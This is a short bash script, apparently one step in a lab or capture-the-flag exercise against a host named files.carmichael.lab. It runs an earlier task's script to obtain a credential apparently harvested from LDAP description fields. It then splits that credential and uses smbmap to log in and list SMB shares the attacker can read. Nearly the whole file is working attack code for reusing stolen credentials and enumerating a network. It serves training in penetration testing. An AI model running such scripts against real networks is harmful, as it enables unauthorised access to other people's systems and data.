#!/bin/bash

TARGET="files.carmichael.lab"

# Consume the credential recovered in Task 9 (user:password form) by
# running that script and parsing its output, rather than hard-coding
# the secret here
CREDENTIAL_LINE=$(./9-ldap_description_hunt.sh)

# Split the consumed credential into its username and password parts
RECOVERED_USER="${CREDENTIAL_LINE%%:*}"
RECOVERED_PASS="${CREDENTIAL_LINE#*:}"

# Authenticate with the recovered credential and re-enumerate shares
# that the anonymous session of Task 3 could not read
RESULT=$(smbmap -H "${TARGET}" -u "${RECOVERED_USER}" -p "${RECOVERED_PASS}" 2>/dev/null \
    | awk '/READ ONLY|READ, WRITE/ {print $1}' \
    | grep -ivE '^(public|backups|IPC\$|ADMIN\$|C\$)$' \
    | head -n1)

if [[ -n "${RESULT}" ]]; then
    echo "${RESULT}: READ granted as ${RECOVERED_USER}"
fi
